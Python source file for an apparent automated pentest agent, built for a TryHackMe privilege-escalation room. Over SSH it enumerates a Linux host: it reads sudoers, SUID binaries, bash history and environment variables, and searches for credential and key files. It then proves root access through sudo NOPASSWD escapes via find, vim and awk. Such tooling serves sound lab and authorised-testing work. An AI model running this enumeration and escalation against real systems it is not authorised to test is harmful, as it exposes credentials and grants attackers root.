#!/usr/bin/env python3
"""
SSH privesc-arena skill: full local enumeration over an SSH foothold.

Designed for the THM "Linux PrivEsc Arena" room (Task 1: find everything), but
works against any Linux host reachable over SSH. Read-only enumeration only.
"""
from __future__ import annotations

import re
from typing import Any, Dict, List, Optional

from ..planner import Context, Skill
from ..protocol import Result

FLAG_RE = re.compile(r"ICSS\{[^}]+\}|THM\{[^}]+\}|FLAG\{[^}]+\}|flag\{[^}]+\}", re.IGNORECASE)
SUID_INTERESTING = re.compile(r"/(sudo|passwd|mount|find|vim|nano|less|more|awk|perl|python[0-9.]*|bash|sh|cp|mv|tar|zip|gcc|xxd|nmap|env|pkexec)$")

ENUM: List[Dict[str, Any]] = [
    {"label": "identity", "cmd": "id; whoami; uname -a; cat /etc/os-release 2>/dev/null | head -3"},
    {"label": "sudo", "cmd": "sudo -l 2>&1; cat /etc/sudoers 2>/dev/null | grep -vE '^#|^$' | head -20"},
    {"label": "suid", "cmd": "find / -xdev -perm -4000 -type f 2>/dev/null; echo ---CAPS---; getcap -r / 2>/dev/null"},
    {"label": "cron", "cmd": "cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d /etc/cron.daily /etc/cron.hourly 2>/dev/null; crontab -l 2>&1"},
    {"label": "services", "cmd": "ps aux 2>/dev/null | head -30; ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"},
    {"label": "home", "cmd": "ls -la /home /root 2>&1; find /home -type f 2>/dev/null | head -50; cat /etc/passwd | grep -vE 'nologin|false'"},
    {"label": "writable", "cmd": "find / -xdev -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|tmp)' | head -40"},
    {"label": "history", "cmd": "cat ~/.bash_history 2>/dev/null | tail -40; find / -xdev \\( -iname '*passw*' -o -iname '*cred*' -o -iname '*.key' \\) -type f 2>/dev/null | grep -vE '^/(proc|sys|usr/lib|usr/share|etc/ssl)' | head -20"},
    {"label": "network", "cmd": "ip -br a 2>/dev/null; cat /etc/hosts 2>/dev/null; mount 2>/dev/null | grep -vE 'proc|sys|cgroup' | head -10"},
    {"label": "flag", "cmd": "find / -xdev -iname '*flag*' 2>/dev/null | grep -vE '^/(proc|sys|usr/share|usr/lib)' | head -20; echo ---; cat /root/flag.txt /home/*/flag* /home/*/user.txt /flag* 2>&1 | head -20; echo ---; env"},
]


class PrivescProofSkill(Skill):
    """After enumeration, prove a discovered sudo vector by running `id` as root."""

    name = "privesc_proof"
    description = "Safely prove a sudo NOPASSWD vector yields root."
    max_steps = 2

    PROOFS = {
        "find": "sudo find / -maxdepth 0 -exec id \\;",
        "vim": "sudo vim -es -c ':!id' -c ':q'",
        "awk": "sudo awk 'BEGIN {system(\"id\")}'",
        "nano": "echo | sudo nano --version >/dev/null",
        "man": "sudo man -P cat man | head -1",
    }

    def __init__(self):
        self._attempted = False

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if self._attempted or not ctx.fact("ssh_target") or not ctx.fact("sudo_nopasswd"):
            return None
        lines = ctx.fact("sudo_nopasswd") or []
        for line in lines:
            m = re.search(r"NOPASSWD:\s*(\S+)", line)
            if not m:
                continue
            binary = m.group(1).split("/")[-1]
            proof = self.PROOFS.get(binary)
            if proof:
                self._attempted = True
                return {"tool": "ssh_exec", "target": ctx.target, "params": {"cmd": f"{proof} 2>&1 | head -5"}}
        self._attempted = True
        return None

    def observe(self, ctx: Context, result: Result) -> None:
        text = result.data.get("text", "") or ""
        if re.search(r"uid=0\(root\)", text):
            ctx.set_fact("root_proof", text.strip()[:300], source=self.name)
            ctx.validator.add(
                title="privesc: root shell via sudo NOPASSWD",
                evidence=text[:800],
                proof_level=4,
                cvss={"vector": "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H", "score": 7.8, "severity": "high"},
            )

    def done(self, ctx: Context) -> bool:
        return self._attempted or bool(ctx.fact("root_proof"))


class SshPrivescSkill(Skill):
    name = "ssh_privesc_enum"
    description = "Enumerate a Linux host over SSH for privilege-escalation vectors and flags."
    max_steps = len(ENUM) + 2

    def __init__(self):
        self._i = 0

    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if not ctx.fact("ssh_target") or self._i >= len(ENUM):
            return None
        return {"tool": "ssh_exec", "target": ctx.target, "params": {"cmd": ENUM[self._i]["cmd"]}}

    def observe(self, ctx: Context, result: Result) -> None:
        label = ENUM[self._i]["label"] if self._i < len(ENUM) else "unknown"
        text = result.data.get("text", "") or ""
        if result.status == "success":
            flags = FLAG_RE.findall(text)
            if flags:
                existing = ctx.facts.get("flags") or []
                ctx.set_fact("flags", sorted(set(existing) | set(flags)), source=self.name)
                ctx.set_fact("flag", flags[0], source=self.name)
                ctx.validator.add(title=f"flag over SSH ({label})", evidence=text[:1000], proof_level=3)

            if label == "sudo" and "NOPASSWD" in text:
                lines = [ln for ln in text.splitlines() if "NOPASSWD" in ln][:5]
                ctx.set_fact("sudo_nopasswd", lines, source=self.name)
                ctx.validator.add(title="privesc: sudo NOPASSWD", evidence="\n".join(lines), proof_level=3)
            if label == "suid":
                suid_part, _, caps_part = text.partition("---CAPS---")
                interesting = [ln.strip() for ln in suid_part.splitlines() if SUID_INTERESTING.search(ln.strip())]
                caps = [ln.strip() for ln in caps_part.splitlines() if "=" in ln][:10]
                if interesting:
                    ctx.set_fact("interesting_suid", interesting[:10], source=self.name)
                    ctx.validator.add(title="privesc: interesting SUID", evidence="\n".join(interesting[:10]), proof_level=2)
                if caps:
                    ctx.set_fact("capabilities", caps, source=self.name)
                    ctx.validator.add(title="privesc: file capabilities", evidence="\n".join(caps), proof_level=2)
            if label == "writable" and text.strip():
                ctx.set_fact("writable_files", text.splitlines()[:20], source=self.name)
            if label == "identity":
                ctx.set_fact("ssh_identity", text.strip()[:500], source=self.name)
                m = re.search(r"Linux \S+ ([\d.]+)", text) or re.search(r"Kernel.*?([\d.]+)", text)
                if m:
                    ctx.set_fact("kernel", m.group(1), source=self.name)
        self._i += 1

    def done(self, ctx: Context) -> bool:
        return self._i >= len(ENUM) or not ctx.fact("ssh_target") or bool(ctx.fact("flag"))
